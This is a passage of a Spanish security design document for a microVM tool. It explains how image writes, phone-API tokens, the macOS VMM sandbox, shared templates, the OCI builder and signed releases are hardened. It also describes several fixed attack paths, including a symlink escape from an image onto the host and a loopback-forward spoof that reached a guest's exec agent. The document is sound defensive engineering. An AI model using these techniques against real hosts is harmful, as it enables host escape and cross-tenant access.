  `-send-data` (filas al proveedor) queda escrito y a la vista en `report ls`. Cada
  ejecución usa una copia nueva del golden que se borra con su clave pase lo que pase, y
  el resultado (datos de la base) va a stdout o a un fichero 0600. La SQL la genera el
  modelo en cada ejecución: la encierran las mismas capas que en `ask` (sqlguard, rol de
  solo lectura, transacción READ ONLY, plazo y LIMIT).
- **`branch`** serializa por repositorio con `flock` sobre `locks/branch-<repo>.lock`
  (0600, abierto con `O_NOFOLLOW` y comprobado de este usuario): dos checkouts a la vez
  no crean dos copias de una rama. El cerrojo es de este host; dos hosts contra el mismo
  daemon no se coordinan. El hook instalado con `-owner` y `-golden` lleva esos valores
  escritos (validados y entre comillas simples; no son secretos).

### 19. `kling db` con Redis y SQLite: la misma regla, o ninguna clave

Las copias Redis (`scripts/db-golden-redis.sh`, ver
[docs/db-engines.md](docs/db-engines.md)) siguen la regla de las de Postgres y MySQL: la
clave del usuario de la aplicación se genera en el host y vive solo ahí
(`copies/<id>/password`, 0600), y al invitado va **su SHA-256** (lo que guarda Redis,
`ACL SETUSER app resetpass #<hash>`) por stdin; en la misma llamada se comprueba con
`ACL GETUSER` que el usuario está activo con **exactamente** ese hash, y si no, la copia
se destruye. El usuario de la aplicación no tiene `@admin` (ni `CONFIG`, ni `ACL`, ni
`SHUTDOWN`, ni `MODULE`), y el servidor arranca sin `DEBUG` ni `MODULE`.

La administración (`default`) usa una clave que **nunca sale del invitado**: se genera
dentro, vive en `/etc/kling-db/redis-admin` (0600, root) y cada copia la estrena al
prepararse, de modo que dos copias del mismo dorado no comparten ninguna clave. Sí viaja
por la red del invitado como cualquier `AUTH`: quien fuera root en la copia la lee, pero
root en la copia ya es dueño de sus datos (la frontera es la microVM, como en Postgres).
SHA-256 sin sal es débil ante un diccionario; con 192 bits aleatorios no hay diccionario
que valga.

Las copias SQLite **no tienen clave**: no hay servidor ni red. Se entra con `kling exec` o
`kling shell`, que el daemon reserva a quien puede operar la máquina; el fichero es 0600
de root dentro. `connect -dsn` y `rotate` se rechazan.

Ni Redis ni SQLite tienen proxy de credenciales: `attach` se rechaza. MongoDB se deja
fuera porque su `createUser`/`updateUser` exige la clave en claro dentro del servidor.

### 20. Escribir dentro de una imagen no sale de ella

Una imagen no es de fiar: la trae quien la construye o la copia (`kling image copy`), y
sus enlaces simbólicos son suyos. `kling image put` (`PUT /images/{name}/files`) y el
recambio del puente escriben dentro como root, así que:

- **Linux** (la imagen montada por loop): la ruta nunca se pasa entera al kernel, que
  resolvería un enlace absoluto de la imagen contra la raíz del host. Se resuelve a mano
  componente a componente con `openat(O_NOFOLLOW)` relativo al directorio anterior; un
  enlace de un directorio intermedio se lee y se sigue dentro de la imagen (un destino
  absoluto desde su raíz, `..` acotado a ella, 40 saltos como mucho), y lo que se crea,
  se lee o se renombra va relativo al descriptor del directorio final (`mkdirat`,
  `openat`, `renameat`). Cambiar un componente por un enlace entre medias hace fallar
  la escritura, no la desvía. El último componente no se sigue: si es un enlace, se
  reemplaza el enlace. Antes de esto, con `usr/local -> /tmp/x` en la imagen, poner
  `/usr/local/bin/f` escribía `/tmp/x/bin/f` en el host (reproducido en el lab con el
  binario anterior; `internal/machine/put_seguro_linux.go`).
- **macOS**: `debugfs -w` sin montar, que no ve el sistema de ficheros del host; los
  enlaces se siguen igual, dentro de la imagen (`put_debugfs.go`).
- **`from_host`** se abre por `os.Root` sobre `/usr/local/lib/kindling`: un enlace de ese
  directorio no lleva a un fichero cualquiera del host.

### 21. La API del teléfono (8091) exige un token, también desde el daemon

`kling-phoned` (el agente de los teléfonos Android, `prototypes/android/phoned`) sirve
en el 8091 del invitado una API que controla el teléfono: tocar, escribir, instalar un
APK (ejecutar código en él). Quien llega a ese puerto: el proxy del daemon (`POST
/machines/{ref}/guest`), el reenvío de `127.0.0.1` del Mac, cualquier proceso del
anfitrión Linux y un nodo de grafo con una arista `link` al 8091. Los dos primeros y el
último marcan desde el anfitrión por el mismo camino, así que **el invitado no puede
saber quién le habla por el origen**. Por eso (#110):

- **Todo salvo `GET /v1/health` exige `Authorization: Bearer <token>`**, también por el
  proxy del daemon. El invitado solo guarda el sha256 de cada token, con un ámbito
  (`read`: pantalla y árbol; `control`: todo), en la RAM de la VM (`/run`, 0600);
  compara todos en tiempo constante, y un fichero ilegible cuenta como vacío.
- **Sin tokens, cerrado.** Un dorado no tiene ninguno (`kling phone golden build` usa
  uno de un solo uso y lo revoca antes de guardar, y lo comprueba), ni un clon hasta que
  su gancho de identidad los recibe por MMDS. Un nodo de grafo hecho del dorado no se
  controla por ninguna arista hasta `kling phone adopt`.
- **El token no pasa por MMDS**: el documento de identidad lleva su sha256. El token de
  control lo genera `kling phone` y lo guarda en el store del daemon (`/store/phone/<id>`),
  que solo se lee con acceso al socket: pedir el token al proxy no añade una confianza
  nueva, y un `curl` al socket sin él solo ve `/v1/health`. Con política de autorización
  (`docs/authz.md`) `/store` es de admin y un inquilino guarda sus tokens en un fichero
  0600 suyo.
- **Dar el control a otro nodo es darle el token** (`kling phone token <tel>`, o
  `-read` para uno que solo ve): una arista sigue siendo una autorización de red (§15) y
  el token la de la API. `-rotate` invalida todos los anteriores sin rehacer la
  identidad.
- `kling phone view` (el muro) y `kling phone mcp` (el servidor MCP) escuchan en
  loopback, contestan solo a un `Host` de loopback (rebinding de DNS) y exigen algo que
  un formulario de otra web no puede mandar sin preflight (`X-Kling-Wall: 1` en los POST
  del muro; `Content-Type: application/json` y una ruta secreta al azar en el MCP).
  Tienen el token de cada teléfono: quien llega a ellos controla los teléfonos.

Lo que no cubre: el token viaja en claro por el tramo anfitrión → invitado, como todo lo
del proxy y de las aristas (§15); y la API no tiene shell (cada ruta valida sus
argumentos), así que un token de control da el teléfono, no root en la VM.

### 22. macOS: `kling-vz` es lo que el invitado tiene delante

En el Mac no hay netns, iptables ni resolver en el host: la pila TCP/IP (gVisor), el DNS
y MMDS de cada invitado corren dentro de su `kling-vz`, que es un proceso del usuario.
Un fallo explotable ahí es código del invitado corriendo como el usuario, así que lo que
ese proceso puede tocar y cuánto puede gastar son barreras en sí mismas.

- **Cuándo NO hay sandbox en Mac.** El perfil se aplica tras la carga del volcado y antes de crear
  la VM, y solo con `KLING_VZ_CONFINE_ROOT` puesta y sin `KLING_VZ_NO_SANDBOX=1`; si no, el
  VMM avisa en su log y corre sin él, con lo que el aislamiento entre máquinas de este apartado
  no existe. Solo el log del VMM lo dice (`kling doctor` no lo comprueba). Por eso un `snap.file` no puede
  decidir qué abre el VMM aunque no haya sandbox (§11): el daemon reapunta kernel y discos.
  Y los dos VMM se firman con hardened runtime (`--options runtime`).
- **El perfil de sandbox aísla a una máquina de las demás** (`vz/cmd/kling-vz/kling-vz.sb`,
  `internal/machine/publicar_volcado.go`). Hasta ahora dejaba a `kling-vz` leer toda la raíz, incluido
  `secrets/snapshot.key` (la clave HMAC y la maestra de la que HKDF deriva la de cada
  `credentials.enc`), escribir en `snapshots/` y `volumes/` enteros y conectar a
  `localhost:*` aunque la máquina no tuviera red: un fallo en la pila de red, el DNS o
  MMDS daba las credenciales de todas las máquinas, reescribir el `mem.file` de
  cualquier dorado (que no lleva hash: es la memoria de cada instancia futura) y
  conectar al agente (exec) de las demás por sus reenvíos. Ahora:
  - **Ficheros**: su directorio y los ficheros exactos de su VM, que se conocen al
    confinarse (justo antes de crear o restaurar, con los discos ya reapuntados): el
    kernel, los discos de solo lectura y el estado que restaura, para leer; su overlay y
    sus volúmenes, para leer y escribir. Nunca `secrets/`, nunca escribir en
    `snapshots/` (dos reglas al final del perfil, por si el daemon le pasara ahí un
    disco). `kling-vz` no necesita ninguna clave de disco, y las credenciales ya no le
    llegan: las recibe `kling-credproxy` (ver 7).
  - **Dorados**: `kling save` pide el volcado en el directorio de la máquina y el
    daemon, que creó `snapshots/<nombre>/`, lo clona (`fclonefileat`) a su sitio. No se
    fía de `kling-vz`: abre el directorio de la máquina y el volcado sin seguir enlaces,
    exige un fichero regular, suyo y con un solo enlace (un hardlink a algo que el VMM
    no puede leer no llega al dorado), clona desde ese descriptor a un fichero que no
    existe, y lo que se escriba después en el origen no llega al dorado. Hasta la
    v0.18 lo hacía un proceso custodio por máquina, confinado en su propio perfil;
    `kling-vz` y `kling-hv` siguen sin poder escribir en `snapshots/`.
  - **Red**: no escucha en ningún puerto TCP. Sus reenvíos (del rango 29000-29999) los
    pide el daemon antes de crear o restaurar la VM, `kling-vz` los abre aún sin
    confinar y el perfil no le deja abrir otro (`FWD=0`; SBPL no tiene rangos de
    puertos y 1000 reglas eran ~36 ms más de `sandbox_init`). Un `kling-vz` tomado no
    puede ocupar el reenvío que suelte otra máquina ni el puerto libre del `-upstream`
    del loopback de una credencial ajena (un Postgres parado), donde el proxy de esa
    otra máquina le habría entregado su clave. El daemon se queda con las direcciones
    de antes de que corriera el invitado, exige que las de después sean las mismas y
    rechaza el reenvío vivo de otra máquina: anunciarlo como suyo desviaría las aristas,
    las credenciales con `UpstreamMachine` y la auditoría a otro invitado. Con un
    daemon anterior, que pide los reenvíos tras arrancar, el perfil sigue dejando
    escuchar en el loopback (`FWD=1`). Sale al exterior solo con egress distinto de none; y nunca
    al loopback del Mac (que para el sandbox incluye `0.0.0.0`). El `-upstream
    127.0.0.1:5432` de una credencial lo marca el daemon, que solo acepta el puerto de
    una credencial de esa máquina, fuera del rango de los reenvíos y que no sea el de
    ninguna máquina, y le entrega el socket por el broker (`linkbroker.KindLoopback`).
    Antes el perfil abría todo el loopback en allowlist salvo el rango, con 1000
    reglas.
  - Probado con `sandbox-exec` y el perfil real (`vz/scripts/sandbox-perfil.sh`): con el
    perfil anterior, 15 de 23 comprobaciones abrían lo que no debían (leer
    `snapshot.key`, otras máquinas y dorados ajenos; escribir dorados y volúmenes ajenos;
    conectar a un reenvío ajeno en los tres modos, también por `0.0.0.0`); con el nuevo,
    ninguna. Y de extremo a extremo en un M4 (macOS 26.5): exec, volumen, freeze/thaw,
    commit a un dorado, arrancar otra máquina de él, egress none/internet/allowlist.
  - **Servicios del Mac**: ni `mach-lookup`, ni `iokit-open`, ni memoria compartida POSIX
    más allá de lo que da `system.sb` (trustd, cfprefsd, logd...). Medido con una VM de
    verdad en macOS 26.5 (arranque, exec, freeze/thaw, stop/start, `save` y `run -from`;
    egress none, internet y allowlist con una credencial cuyo proxy verifica TLS):
    Virtualization.framework no pide más, y un `kling-vz` tomado ya no llega al
    portapapeles, a securityd (el llavero) ni a tccd. Con pantalla (`GFX`) se mantienen
    IOKit y la memoria compartida, que usa el scanout por IOSurface (no medido sin
    ellos). Ni `kling-vz` ni `kling-hv` ven ya los metadatos (nombres, tamaños) de los
    ficheros de las demás máquinas. `sandbox-perfil.sh` comprueba las tres búsquedas como denegadas.
  - **Memoria**: Darwin no deja ponerle techo de memoria a un proceso sin privilegios:
    `setrlimit(RLIMIT_AS)` y `RLIMIT_DATA` dan `EINVAL` por debajo del espacio de
    direcciones que el proceso ya reserva (medido en macOS 26.5: 8 y 64 GiB rechazados)
    y el límite de jetsam (`memorystatus_control`) da `EPERM`. Lo que hay es la admisión
    por memoria declarada (§12) y, con `cpu_pct`, el freno de CPU, que aplica el propio
    `kling-vz` y que uno tomado puede dejar de aplicar.
  - Lo que queda: su propio directorio es suyo (el daemon lee de ahí el volcado de una
    congelación y el registro de auditoría), y con egress internet o allowlist sale a
    lo que la red del Mac alcance, filtrado por la política en el propio proceso.
- **Los reenvíos de `127.0.0.1` solo aceptan al mismo usuario, por dirección y puerto**
  (`vz/internal/peercred`). macOS no da las credenciales del otro extremo de un socket
  TCP, así que `kling-vz` busca entre los procesos de su usuario el socket que es el otro
  extremo. Hasta ahora comparaba solo los puertos, y en un Mac multiusuario otro usuario
  podía hacer `bind(IP-LAN:X)` + `connect(127.0.0.1:P)` con el puerto `X` de una
  conexión abierta del daemon: el reenvío la aceptaba y le daba el agente del invitado
  (exec). Ahora el socket tiene que ser IPv4 y casar en las dos direcciones además de en
  los dos puertos.
- **Lo que el invitado abre contra `kling-vz` está acotado, también en egress none**
  (`vz/internal/vnet`, `vz/internal/egress/dns.go`). Cada flujo UDP y cada conexión TCP al
  53 retienen goroutines hasta su plazo de inactividad, y no había tope: 3000 flujos al 53
  dejaban ~2800 goroutines vivas, y cada consulta abría su socket hacia el upstream. Ahora,
  por máquina: 64 flujos UDP al 53 y 64 conexiones TCP al 53 a la vez (por encima, el
  flujo se descarta y la conexión recibe un RST), 256 flujos UDP de salida, y hacia el
  upstream los mismos topes que el resolver de Linux: 32 consultas en vuelo y un cubo de
  200/s con ráfagas de 400 (por encima, SERVFAIL sin tocar la red), también para las
  búsquedas del proxy de credenciales. Una respuesta del upstream con otro id o con otra
  pregunta no se entrega ni siembra la allowlist (como `responseMatches` en Linux).
- **`kling-hv`: el invitado no retiene la VM fuera de freeze, commit ni squeeze**
  (`vz/internal/hvvm`). Un lote de virtio-blk se corta tras 64 MiB de datos o, entre
  peticiones, en cuanto la VM se está pausando, y una sola lectura o escritura de más de
  64 MiB falla con un error de E/S (Linux manda unos pocos MiB por petición salvo que se
  suba `max_sectors_kb` a mano). Los informes de páginas libres del balón van acotados.
  Un pánico en el servidor FUSE de virtio-fs contesta `EIO` a esa petición y se apunta en
  vez de tumbar el VMM; un aborto de datos que el VMM no sabe decodificar se inyecta en el
  invitado en vez de terminar la VM, y el desfase del RTC restaurado se acota.
- **El DNS del invitado va a `1.1.1.1`, no al resolver del Mac** (`vz/internal/egress`).
  Se reenviaba al primer `nameserver` de `/etc/resolv.conf`, que en un Mac suele ser
  privado (el router, una VPN, el DNS de la empresa): con egress internet el invitado
  resolvía nombres de la intranet por split-horizon (`intranet.corp` → `10.x`) y podía
  reconocer la red interna aunque no pudiera conectar a ella. Ahora, como en Linux,
  el upstream es público y fijo. Consecuencia: en una red que bloquee `1.1.1.1:53`
  el invitado no resuelve (tampoco en Linux), y los nombres que solo existen en el DNS
  del Mac (VPN, `.local`) no los ve, que es justo lo que se quería.

### 23. Una plantilla compartida entrega lo que lleva a todos los inquilinos

Con política de autorización ([docs/authz.md](docs/authz.md)), `shared_templates` deja que
cualquier inquilino haga `run -from` (o `sandbox -from`) de un snapshot de admin. El
inquilino no puede cambiar ni borrar la plantilla, pero **cada instancia suya recibe todo
lo que la plantilla trae**, y compartirla es decidir dárselo a todos:

- **Sus credenciales.** Las de plantilla (`PUT /snapshots/{name}/credentials`,
  `secrets/credentials/<plantilla>.enc`) se entregan a cada máquina que nace de ella, la
  del inquilino incluida. La clave no entra en el invitado (§7), pero el inquilino puede
  **usarla**: cualquier petición suya a los dominios de la allowlist sale con ella, con los
  permisos que tenga en el servicio de fuera. Las que se aten a la plantilla después de
  compartirla valen igual para las instancias nuevas. El registro de auditoría del proxy
  dice qué máquina usó la credencial (y su `kling.owner`), no la impide.
- **Su memoria y su disco.** La plantilla es una foto del invitado: lo que el admin dejó
  en su RAM o en su overlay (un token en una variable de entorno, una caché, un fichero de
  configuración con una clave) lo lee el inquilino desde dentro de su instancia, con
  `exec` si la plantilla se hizo con `AllowExec` o desde el propio servicio si no.
- **Sus volúmenes.** Una plantilla de un admin que lleve volúmenes los reengancha en la
  instancia del inquilino (la única vía por la que un inquilino llega a un volumen).
- **Por nombre, no por contenido.** `shared_templates` lista nombres: si el admin borra
  `python` y hace otro snapshot sin dueño con ese nombre, el nuevo queda compartido sin
  tocar la política. (Uno con dueño no se comparte aunque esté en la lista.)

Por eso: comparta solo plantillas hechas para eso, sin credenciales ni secretos en la
memoria o el disco, o con credenciales de un servicio de fuera que den lo mismo a todos
los inquilinos (una cuenta de solo lectura, con su propia cuota, y `-allow-request` para
acotar las rutas). Lo que es de un inquilino va en una plantilla suya (sin compartir), o
en credenciales de máquina que se atan a cada instancia (`POST
/machines/{ref}/credentials`) después de crearla. Revise `kling template inspect
<plantilla>` (dominios con credencial, volúmenes, `allow_exec`) antes de añadirla a
`shared_templates`.

### 24. El constructor `oci` no corre como root

Importar una imagen de Docker baja de internet, descomprime y parsea tars hostiles
(`internal/oci`, `internal/zstd`, `internal/ext4`). Los demás constructores del daemon corren como root;
`oci` no lo necesita, así que en Linux corre con un usuario propio (`-build-as`,
`KLING_BUILD_AS`, por defecto `kindling-build`). Medido en el lab importando
`postgres:17-alpine`:

```
Uid:         996   996   996   996
Groups:      (ninguno)
CapEff:      0000000000000000
NoNewPrivs:  1
Max open files 4096 · Max data size 8 GiB · Max processes 512 · Max core file size 0
```

- **Otro usuario que el del VMM**, y el daemon rechaza que sean el mismo: el VMM no toca
  la caché de blobs ni los builds en curso, y el constructor no manda señales a los VMM
  ni escribe en los volúmenes.
- **Solo escribe lo suyo**: su directorio de trabajo (`build/` es de root 0711) y su
  caché, `cache/builder` (0700), aparte de la de los constructores que corren como root.
- **El daemon valida lo que deja**: la imagen sin seguir enlaces, regular, suya y con un
  enlace duro, y la mueve él a `images/`; `recipe.json` también sin seguir enlaces.
- **Entorno de lista blanca**: el del daemon no llega (puede llevar secretos).
- **De uno en uno, y barrido**: antes y después de cada construcción el daemon mata los
  procesos que queden con ese uid. Por eso tiene que ser un usuario de sistema dedicado
  (uid ≤ `SYS_UID_MAX`; uno de persona o `nobody` se rechaza), y las construcciones van
  en fila en todo el host (`/run/kindling-build-<uid>.lock`), no solo en un daemon.
- **El descompresor de zstd es propio y acotado** (Go sin dependencias): la ventana de un
  marco no pasa de 128 MiB, la historia que guarda, de esa ventana más la mitad (o 1 MiB):
  una capa de `--long=27` se descomprime con ~232 MiB de RSS, y de las zstd se descomprimen dos
  a la vez como mucho, así que el total no crece con los núcleos del host. Una entrada mala
  es un error, no un pánico ni un bucle (lo prueban un fuzz y un caso hecho a mano por cada
  comprobación). Lo descomprimido
  de todas las capas tiene el mismo tope que con gzip, 8 veces `max_mb`.
- **Su caché no se cree**: como la puede escribir, lo que saca de ella se rehashea
  siempre antes de usarlo; un constructor comprometido no envenena los imports
  siguientes.
- **La caché verificada es de root**: tras una construcción correcta, con el constructor
  ya barrido, el daemon copia a `cache/verified/oci` (root, del grupo del constructor,
  0750/0640) los blobs que usó,
  hasheando lo que copia y sin seguir enlaces (su caché, a través de un `os.Root`, y solo
  si el barrido de sus procesos acabó limpio); uno cambiado no entra, ni uno disperso, ni
  más bytes por pasada que el tope de la caché. El constructor la
  lee sin rehashear solo si todo el camino es de root sin escritura para otros, y no
  puede escribir, renombrar ni borrar nada en ella. Las cachés se barren con tope
  (`daemon.build_cache_max_gib`, `daemon.build_cache_max_days`), primero lo no verificado;
  lo que la construcción dice haber usado se guarda solo mientras quepa en el tope.
- **Las capas privadas no son de las demás construcciones**: solo lo bajado sin
  credenciales (lo que cualquier construcción, que tiene red, podría bajar) va a la
  verificada de todos, `cache/verified/oci`. Lo bajado con `kling registry login` va a
  `cache/verified/registry-<sha256 del host>` y lo de un archivo a
  `cache/verified/archive-<digest del manifiesto>`; cada una es de root 0700 y el daemon
  solo la abre (0750, del grupo del constructor) mientras construye una imagen de ese
  mismo origen, y la vuelve a cerrar con el constructor ya barrido. Esas construcciones
  tampoco escriben en la caché compartida del constructor (`cache/builder`), sino en
  una dentro de su directorio de trabajo, que se borra al acabar; y la caché de blobs de
  root (`cache/oci`, donde espera lo subido) es solo de root: antes de construir un
  archivo, el daemon enlaza en su verificada los blobs que nombra su manifiesto (que lee
  como JSON acotado, comprobado por su sha256). Así un constructor comprometido por una
  imagen pública no lee las capas de una privada ni de un archivo, ni uno de un registro
  las de otro. Lo que sigue viendo: las de su propio origen (las de otras imágenes del
  mismo registro privado, o de ese mismo archivo) y las públicas. El daemon tampoco pasa
  a la verificada de todos nada que no estuviera en la caché del propio constructor
  (la lista de lo usado la escribe él, y con un digest sacaría lo ajeno). `kling registry
  logout` borra la verificada de su registro.
- **Las capas no son de las demás cuentas del host**: la verificada (todas sus partes)
  es de root con el grupo del usuario de construcción, directorios 0750 y blobs 0640
  (sin usuario de construcción, 0700/0600), y `cache/oci`, 0700/0600 siempre. Una
  imagen privada o de un archivo no se puede listar ni leer desde otra cuenta. Lo de
  versiones anteriores (0755/0644) se cierra la primera vez que se usa cada caché.

Sin ese usuario (o en macOS, o con el daemon sin root) corre como el daemon y se avisa
al arrancar. `debian` y `android` siguen como root. Detalle en
[docs/imagenes.md](docs/imagenes.md).

**Credenciales de registros privados** (`kling registry login`): viven en el daemon,
`$KLING_ROOT/registries.json` (root 0600, en claro como `~/.docker/config.json`), no en
el `spec` de la construcción, que va a la receta. La contraseña llega al CLI por stdin
(sin eco en una terminal), nunca por argv; `GET /registries` no la devuelve. Cada
construcción `oci` recibe solo las del registro de su referencia, en un fichero 0600
suyo en su directorio de trabajo que borra al leerlo, ni por argv ni por el entorno; no
salen en el log de la construcción, la receta, `state.json` ni los eventos. El cliente
OCI solo las manda a ese registro (por https salvo localhost) y a su servicio de tokens
si está en su dominio, y quita `Authorization` en cualquier redirección a otro
host:puerto (el CDN de las capas). Un constructor comprometido por una imagen de ese
registro las ve: tienen que ser de solo lectura (un token con `read:packages`, no la
contraseña de la cuenta).

### 25. El entorno de `run -e` va por MMDS, y se congela con la máquina

`kling run -e` da el entorno a la máquina, no a la imagen: viaja en el cuerpo de la
petición, el daemon lo deja en MMDS antes de arrancar y lo borra en cuanto el agente
contesta, y solo guarda los nombres (`env_keys`); no va a argv, `state.json`, logs ni
`inspect`. Pero vive en la RAM del invitado (el entorno del servicio), así que `freeze`
(también el de `on_ttl`), `fork` y `save` lo escriben en el `mem.file` (0600 del
daemon), y las copias de una plantilla lo heredan. Es distinto de los secretos de
sesión (`kling machine secret`), que marcan la máquina (`has_secrets`) y no dejan
congelarla: el entorno es configuración. Un secreto que no deba tocar nunca el disco
va por `machine secret` o por el proxy de credenciales. Una imagen cuyo agente no sabe
leer el entorno hace fallar la máquina en vez de arrancar su servicio sin él.

### 26. Importar un archivo (`image import -archive`): nada se usa sin su sha256

`kling image import -archive` lee un `docker save` o un layout OCI en la máquina del CLI
y sube sus blobs al daemon (`PUT /oci/blobs/{digest}`, solo admin). El archivo no es de
fiar más que una imagen de un registro:

- **El CLI valida la estructura antes de subir nada**: nombres sin `..` ni absolutos,
  ningún enlace (simbólico o duro) que salga del archivo, sin entradas repetidas ni
  ficheros dispersos, JSON acotados (4-8 MiB), un tope de entradas y el `-max-size`. Un
  enlace interno se resuelve en el índice del tar, nunca en el disco; en un layout en
  directorio no se sigue ninguno (`os.Root`, fichero regular, el mismo que se comprobó).
- **El daemon no se fía del CLI**: la ruta de un blob sale solo de su digest (lista
  blanca `sha256:<64 hex>`), el cuerpo tiene que traer `Content-Length` (hasta 16 GiB) y
  el blob solo se renombra a la caché si su sha256 es el del digest. Lo que hay en la
  caché con un nombre es siempre ese contenido, lo suba quien lo suba.
- **El constructor comprueba la cadena entera**, sin red: el manifiesto por su digest
  (el que fija la receta), la configuración y cada capa por los suyos, y en las capas sin
  comprimir que su digest sea el `diff_id` de la configuración. Con el usuario de
  construcción (24) no lee la caché de root (solo de root): el daemon enlaza antes, en
  la verificada de ese archivo, los blobs que nombra su manifiesto, y solo esa
  construcción (y las siguientes del mismo archivo) la lee. Otra construcción, aunque
  la comprometa una imagen hostil, no llega a las capas del archivo.
- **El constructor de un archivo no recibe credenciales**: su `ref` sale del propio
  archivo (las etiquetas que escribió quien lo hizo), así que un `source: archive` no
  lleva las de ningún registro aunque la etiqueta nombre uno privado.
- **La receta no filtra el host del CLI**: guarda `source: archive`, el nombre que traía
  la imagen y el digest; la ruta del archivo no sale de la máquina del CLI.

La caché de blobs de root tiene el tope de las del constructor
(`daemon.build_cache_max_gib`): se barre después de cada construcción (lo más viejo
primero, nada de menos de 2 horas: lo que espera a su construcción, y nunca mientras
otra construcción o subida la usa) y una subida que no cabe ni barriendo es un `507`.

### 27. El init en Go de las imágenes sin `sh`

En una imagen de Docker sin `sh` (distroless, `scratch`) el init es `kling-guest`
llamado como `/sbin/overlay-init` (`pkg/guest/init.go`). Hace lo mismo que
`minimal-init.sh` y nada más: no ejecuta ningún programa de la imagen antes del agente
(ni `/entrypoint`, que ni siquiera se escribe), y el servicio lo sigue arrancando el
agente con su `USER`. Se niega a correr si no es PID 1: un `overlay-init` lanzado a mano
en el anfitrión no monta ni hace `pivot_root`. Lee `/etc/kling/env` como datos (solo
`export CLAVE='valor'`, con las comillas simples de sh, también de varias líneas, sin
interpretar nada más) y de una orden que no entiende avisa con su número de línea, nunca
con su contenido. Las sondas de esas imágenes son `#!` al agente: lo que
ejecutan es el argv del `HEALTHCHECK` de la imagen, sin shell, igual que en Docker.

### 28. `kling upgrade` no instala nada sin verificar, y deja volver

`kling upgrade` baja la release solo por https (también las redirecciones), con
tamaño acotado, y no acepta un binario que no esté en el `SHA256SUMS` de esa misma
release o cuyo hash no coincida; con `-from-dir`, lo mismo con el `SHA256SUMS` del
directorio, y sin él se niega salvo con `-insecure` explícito. Todo se verifica y el binario nuevo se ejecuta en seco (`upgrade -schemas`,
contra ningún daemon) **antes** de parar nada. Se cambia por `rename` desde un
temporal del mismo directorio, nunca escribiendo encima, y lo de antes queda en
`<raíz>/upgrade/backups` (0700 del daemon) para la vuelta atrás. Lo que se
ejecuta y se instala es la copia ya verificada en `<raíz>/upgrade/<etiqueta>`
(0700), no el fichero de origen: cambiar el de `-from-dir` después de
verificarlo no cuela nada. En Linux corre como root (`sudo`), y las extensiones
de cada usuario se las deja a su `kling upgrade -cli`. No pasa
nada por argv que no sea público (etiqueta, rutas, la unidad), y del entorno del
daemon solo lee `KLING_LIB_DIR` (y, para un `-rollback` con el daemon caído,
`KLING_ROOT` y `KLING_SOCKET` de la unidad y su `EnvironmentFile`, sin leer ni
guardar otras claves). Solo reinicia el daemon si el proceso que
escucha en el socket (`SO_PEERCRED`/`LOCAL_PEERPID`, lo dice el kernel) es el
de la unidad o el agente de launchd: un `KLING_HOST` hacia otro daemon no hace
cambiar y reiniciar el de producción; con el daemon caído, si el socket de la
unidad es el que se espera. Dos `kling upgrade` sobre la misma raíz no corren a
la vez (`flock` en `<raíz>/upgrade/.lock`). El `SHA256SUMS` va firmado (ver 29).

### 29. Releases firmadas y con procedencia

Cada release publica `SHA256SUMS.minisig`, la firma ed25519 de su `SHA256SUMS` en
el formato de minisign, y una atestación de procedencia SLSA de cada asset
(`actions/attest-build-provenance`, con el OIDC del job y sin claves). La clave
privada solo existe en el secreto `KLING_RELEASE_SIGNING_KEY` del environment
protegido `release` y en una copia fuera de línea; las públicas van compiladas en
`internal/upgrade/firma.go` (`clavesRelease`, varias para rotar) y en
`scripts/install.sh`. `kling upgrade` y la descarga de imágenes de `kling up`
comprueban la firma antes de fiarse de ninguna suma: de una clave de confianza,
sin alterar el comentario de confianza y **para esa etiqueta** (`tag:`), para que
el `SHA256SUMS` firmado de una release vieja no sirva para colar sus binarios en
otra. Un fallo de red al pedir la firma es un error, no «release sin firma». Una
release sin firma se acepta con un aviso solo antes de `v1.0.0`
(`upgrade.FirmaObligatoriaDesde`): desde ahí la rechazan tanto un kling 1.x como
cualquier kling que baje una release ≥ 1.0. Desde un kling 1.x, `-from-dir` también
la exige: un directorio sin `SHA256SUMS.minisig` se rechaza salvo con `-insecure`
(para binarios compilados por uno mismo; avisa y comprueba el `SHA256SUMS` si lo hay),
y una firma inválida o de otra clave es un error también con `-insecure`.
`kling plugin install` (y las extensiones que actualiza `kling upgrade`) sigue la
misma regla con las claves de release: firma obligatoria desde 1.0.0, `-insecure`
acepta un `SHA256SUMS` sin firma y una firma presente siempre se comprueba; `-file`
instala un binario local sin firma. `install.sh` exige `minisign` desde v1.0.0
(`KLING_INSECURE_NO_MINISIGN=1` lo salta, con aviso y solo sha256); antes, sin él,
solo sha256 con un aviso. Homebrew solo comprueba sha256 (la
fórmula sale del `SHA256SUMS` firmado). Detalles, rotación y verificación a mano
en `docs/firmas.md`.

Límites: quien tenga la clave privada (o pueda publicar en el environment
`release`) firma lo que quiera hasta que se rote; no hay lista de revocación, así
que una clave comprometida se retira sacándola de `clavesRelease` en la siguiente
release, y los kling anteriores siguen fiándose de ella. `-insecure` y `-file` dejan
la integridad en manos de quien los usa.

## Lo que NO está resuelto

Se enumera a propósito, porque una lista de garantías sin sus límites es propaganda:

- **Jailer con salida explícita.** Desde este cambio es obligatorio por defecto en Linux
  (ver 11): arrancar sin él exige `KLING_JAILER=0` a propósito, y eso deja un aviso en el
  log. Quien lo pone y no lo lee sigue corriendo el VMM con el sistema de ficheros del
  host y los permisos de su usuario, que es el mismo para todas las microVMs: un VMM
  comprometido controla los VMM y los discos de las demás (ver 11). `KLING_JAILER=1` sin
  usuario de servicio jailea como root, con el riesgo que 11 explica.
- **El NAT de vuelta del router (hairpin) no se filtra.** Con `internet`, la IP pública de
  la propia red no está en ningún rango bloqueado, y los puertos que el router redirija a
  la LAN se alcanzan por ella (ver 3).
- **Cuota de disco por overlay, no por host.** Cada overlay es disperso y de tamaño
  lógico fijo al nacer: 512 MiB por defecto, de 64 MiB a 256 GiB con `run -disk`
  (`KLING_MAX_DISK_MIB` baja el máximo). La admisión por disco (ver 12) rechaza una
  máquina cuyo `-disk` no quepa en el disco libre y crear máquinas nuevas con el disco
  casi lleno, pero no reserva: las que ya corren pueden seguir llenando los suyos hasta
  su tamaño, y entre todas pasar de lo libre.
- **El cifrado en reposo es cosa del disco, no de kindling.** `kling status -v` dice si
  `$KLING_ROOT` está sobre dm-crypt; si no, quien tenga el disco tiene la memoria de las
  microVMs. Receta en `docs/cifrado.md`.
- **Sin política de autorización, el daemon confía en quien alcanza su socket.** Es el
  modo por defecto (sin `/etc/kling/authz.json`), y `kling doctor` lo avisa: si entras,
  puedes con todo. Con política ([docs/authz.md](docs/authz.md)) quien no tiene regla no
  puede nada y un inquilino solo lo suyo, pero es un MVP: los nombres de máquinas,
